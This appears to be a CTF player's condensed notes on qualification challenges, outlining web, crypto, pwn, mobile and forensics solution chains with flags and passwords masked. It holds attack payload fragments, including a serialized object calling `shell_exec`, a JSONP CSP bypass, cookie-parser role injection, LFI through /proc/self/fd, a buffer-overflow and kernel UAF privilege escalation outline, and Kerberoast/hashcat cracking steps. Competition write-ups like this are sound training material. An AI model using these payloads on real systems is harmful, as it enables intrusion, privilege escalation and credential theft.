# STDiO CTF 2026 — Qualification (19 repos)

Challenge flag literals and password/key values are masked; only the shape of the technique is kept.

## Web

- `.git/HEAD` 404 vs 200 is the first probe for every web challenge -> if 200, dump `.git`
- Origin IP is hidden -> SSRF callback leaks the IP via UA -> `<IP>.sslip.io` + Worker CORS relay (`X-Cors-Headers`) -> dump `.git` pack -> `git show <commit>:.env` yields `FLAG_KEY` -> `UNION SELECT AES_DECRYPT(UNHEX(value),key)`
- second-order SQLi: payload is truncated to 15 chars per row (`*/value/*`) then concatenated later -> steal `admin_token` via LFI `/proc/self/fd/N` (brute fd 3-45, read `f[0],f[1]`) + pickle `O:8:"FlagRead":0:{}` + `expr=__destruct{shell_exec('/readflag')}`
- XSS + cache deception: `robots` -> `/dev-warning` token -> JSONP `cb` bypasses `script-src 'self'` (`'`->`%27`, `+`->`%2B`, end with `//`) -> prime `GET /e/id` -> `POST /review ref=/e/id` (not `/n/`) -> nginx `proxy_cache_key $uri` serves the cache to the bot -> replay `session` at `/<token>/flag`
  - detect: after priming, a logged-out `GET` still returns 200 (normally it must be 403)
- open redirect + cookie confusion: `POST /api/report {url:"https://www.google.com/url?q=ATTACKER"}` passes the allowlist -> bot XSS -> `window.open(/refresh-cookie)` (SameSite-less) + `POST /api/promote {role:'j:"super_admin"'}` -> `cookie-parser` decodes `j:` as JSON and grants the role
- simple session gate: `POST /api/join-discord` sets a cookie -> `GET /api/flag` (read `src/app.py` to find the route first)

## Crypto

- adaptive ECB: `C_i = AES(K,P_i) XOR BE32(i)*4` — no repeated blocks because of the salt; try a tiled pairwise-XOR pattern, strip the salt, then cluster bg/fg (`Counter` + 4x4 tiles) -> recover the flag image
  - requires a known-prefix/block-align bootstrap before clustering
- Dual_EC backdoor: if we can choose `P,Q` ourselves -> set `P = eQ` (`y^2=x^3+b`, `p%3==2`, `#E=p+1`), brute the top bits `2^16` + Tonelli-Shanks, use the second block as an oracle
  - requires a 2-block prefix bootstrap before walking the keystream
- codec chain (fragments): diary Hex->b64->reverse->binary->ROT13; locket b64 5 rounds; ring `chr(i+40)`
- lore-as-key: diadem XOR `<lore-key>` -> `<derived-key>`; nagini XOR `<lore-key>` -> `<derived-key>`; cup time-gate `1981-10-31` (`faketime`/patch); final `POST 7 values` -> `md5(dash-joined)==<md5-prefix>` -> AES-128-ECB(`<key>` in an HTML comment)+b64

## Pwn

- TOCTOU multi-session (dream-diary P1): `SLEEP(cleared=1)` arms, `WAKE` checks then `deliver_kick` reloads the chart if `layer>1` -> shell. Use 2 connections: A `SLEEP`->`WAKE`->blocks at name, B `DIVE(L2)`, A sends the name
- IP-pinned seccomp (P2, `chall.c:116`): `read(0, entry[64], 104)` -> 40B overflow -> `jmp rsp @0x401160` (ET_EXEC, no PIE, no canary); seccomp allows only `dream_*` + read/write/exit -> wrapper/SROP opens flag2 (0400)
- page-UAF (P3, `dreams.ko`): stage -> free 4K victim -> PCP spray -> glimpse confirms the PMD -> reflect mirror read-only -> scan phys to find the inode -> `DREAM_MEND` patches cred/inode and reads `/mnt/flags/flag3` (CD-ROM ro)
- Windows host: never `./elf` — parse the header with Python (`pyelftools`) then move the dynamic work to WSL/Docker; the P1->P2->P3 chain must be scripted end-to-end

## Mobile

- APK challenge -> **git history before decompiling**: `git log --all -p -- challenge.yaml` once contained `flags.static` directly
- Flutter APK: a thin `classes.dex` + `lib/*/libapp.so` (Dart AOT) + assets `DPK2` -> `blutter`/`reFlutter`, `strings libapp.so` to find counters/HMAC
- save seal: `shared_preferences` has `collectionHmac`/`premiumPullsHmac`; after editing the static save you hit `INVALID SAVE SIGNATURE` -> extract the key from `libapp.so` or Frida-hook `Random/summon/save-verify`
- gacha/pity: exploit the economy (force hard pity), do not brute-force randomness

## Forensics

- pcap-as-quiz: Flask portal with 15Q, ClickFix `verify.html->update.ps1`, MinIO C2 poll every 30s -> `corp.kdbx` + BloodHound.zip
  - measure the poll with `frame.time_epoch`; carving S3/MinIO ops = tasking
- `.kdbx` in a pcap -> `keepass2john` + hashcat (`<password>`)
- Kerberoast: filter `kerberos.msg-type==10` (TGS-REQ), pull the SPN -> hashcat 13100 (`<user>:<password>`), follow SMB exfil with `smb2.filename` + `ip.addr==DC`, tunnel with ligolo
- Teams artifact: Chromium IndexedDB LevelDB (`https_teams.live.com_0.indexeddb.leveldb/LOG|LDB`) -> `strings` / `plyvel` / `ccl_chromium_indexeddb`
- UE IoStore (neon-workshop): `.pak/.ucas/.utoc` + `MyItem.vdf` -> `strings _P.pak | grep '\.\./\.\.'` finds `StagedDrop/s.bat` + C2 `<c2-host>:<port>` -> `repak`/`UnrealPak -List`
- quiz portal: read `src/run.py` before opening the pcap — answers are in `QA`, `MAX_WRONGS=5` lockout 300s
- audio (`Dream.wav` 86s stereo): corr ~1.0 dual-mono, carriers 1420/3570/4115Hz, >18kHz ~6% -> reverse -> 0.5x/2x/8x -> spectrogram/SSTV -> bandpass 18-24kHz -> stereo diff
  - if `solve/solve.py` is a stub (`assert any(...)`) = no real solver yet, go manual immediately

## Misc

- Before trusting a solver in a challenge: open and read it -> if it is a TODO stub, do not wait for CI
- Characters/lore in the challenge = key material (names, dates, quotes)
